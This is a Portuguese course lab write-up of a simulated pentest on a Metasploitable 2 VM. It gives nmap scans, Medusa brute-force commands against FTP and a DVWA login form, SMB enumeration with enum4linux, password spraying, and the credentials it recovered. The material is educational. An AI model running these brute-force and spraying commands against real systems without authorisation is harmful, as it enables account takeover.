# Ataque-em-VM

Desafio proposto pelo curso **"Santander - Cibersegurança do Zero a prática"**, fazendo uma simulação de um ataque brute force através do **Medusa** e do **Kali Linux**, no **Metasploitable 2**.

---

## ⚙️ Ambiente Utilizado

- **Máquina Atacante:** Kali Linux
- **Máquina Alvo:** Metasploitable 2 (`192.168.56.101`)
- **Rede:** Interna (*host-only* — `192.168.56.0/24`)
- **Ferramentas:** `ping`, `nmap`, `ftp`, `medusa`, `enum4linux`, `smbclient` e DevTools do navegador

---

## 📂 Arquivos Adicionais (Wordlists e Saídas)

### Wordlists para FTP e HTTP (`user.txt` e `pass.txt`)
```bash
echo -e "admin\nuser\nqwerty\nmsfadmin\npassword" > user.txt
echo -e "password\nSenha123\nsenha123\n123456\nmsfadmin" > pass.txt# Ataque-em-VM
```
### Wordlists para Password Spraying SMB (`smb_users.txt` e `smb_pass.txt`)
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > smb_pass.txt
```
### Relatório do enum4linux (`enum4_output.txt`)
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

---

## ✅ Passo a Passo da Execução

### 1. Testando a Conexão

Validação do IP da máquina alvo (192.168.56.101/24 na interface eth0) e teste de conectividade a partir do Kali Linux.

```bash
# Na máquina alvo (Metasploitable 2):
ip a

# No Kali Linux:
ping -c 3 192.168.56.101
```
### 2. Enumerando Portas e Verificando FTP

Varredura de portas e versões de serviços com nmap e teste inicial de conexão ao serviço FTP.

```bash
nmap -sV -p 22,21,80,445,139 192.168.56.101
ftp 192.168.56.101
```

Principais serviços encontrados:

    21/tcp — ftp (vsftpd 2.3.4)

    22/tcp — ssh (OpenSSH 4.7p1)

    80/tcp — http (Apache httpd 2.2.8)

    139/tcp e 445/tcp — netbios-ssn (Samba smbd 3.X - 4.X)

### 3. Criando Wordlists (`user.txt` e `pass.txt`)

Criação das listas de usuários e senhas simples no diretório home (~) para os testes de força bruta.

```bash
echo -e "admin\nuser\nqwerty\nmsfadmin\npassword" > user.txt
echo -e "password\nSenha123\nsenha123\n123456\nmsfadmin" > pass.txt
```

### 4. Utilizando Medusa para Descobrir a Combinação Correta (FTP)

Execução do ataque de força bruta contra o serviço FTP (-M ftp) utilizando 6 threads (-t 6).

```bash
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M ftp -t 6
```

Credencial encontrada:
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]

### 5. Identificação dos Parâmetros Utilizados pelo DVWA

Inspeção da requisição POST no formulário de login (http://192.168.56.101/dvwa/login.php) usando a aba Network (Request → Form data) do navegador.

    Endpoint: /dvwa/login.php

    Campos do formulário: username, password e Login=Login

    Mensagem de erro em falha: Login failed

### 6. Definição dos Parâmetros para Brute Force (HTTP / DVWA)

Montagem do comando medusa multilinha utilizando o módulo http.

```bash
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

### 7. Resultado Após Encontrar Credenciais Válidas

Saída do medusa exibindo combinações marcadas como [SUCCESS].

    Observação técnica: na execução, o medusa exibiu avisos WARNING: Invalid method para PAGE., FORM. e FAIL=Login failed., o que pode gerar falsos positivos caso o filtro de falha não seja interpretado corretamente pela versão do módulo.

### 8. Login Executado no DVWA

Acesso autenticado à aplicação em http://192.168.56.101/dvwa/ com o usuário admin.

### 9. Coletando Informações Relevantes para SMB

Enumeração SMB/NetBIOS no alvo com enum4linux, salvando a saída em enum4_output.txt.

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

Informações identificadas:

    Workgroup/Domain: WORKGROUP

    Usuários conhecidos: administrator, guest, krbtgt, domain admins, root, bin, none

    NetBIOS ativo: METASPLOITABLE

  ### 10. Criando Wordlists para Password Spraying

Criação das listas reduzidas smb_users.txt e smb_pass.txt para testar senhas comuns no serviço SMB.

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > smb_pass.txt
```

  ### 11. Password Spraying em um Módulo SMB

Execução do medusa com o módulo smbnt, utilizando 2 threads (-t 2) e timeout de 50 segundos (-T 50).

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P smb_pass.txt -M smbnt -t 2 -T 50
```

Credencial encontrada:
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]

 ### 12. Provando que o Pentest Deu Certo (Validação no SMB)

Validação da credencial descoberta (msfadmin / msfadmin) listando os compartilhamentos SMB do servidor com smbclient.

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

Compartilhamentos listados: print$, tmp, opt, IPC$, ADMIN$ e msfadmin (Samba 3.0.20-Debian, workgroup WORKGROUP).



    
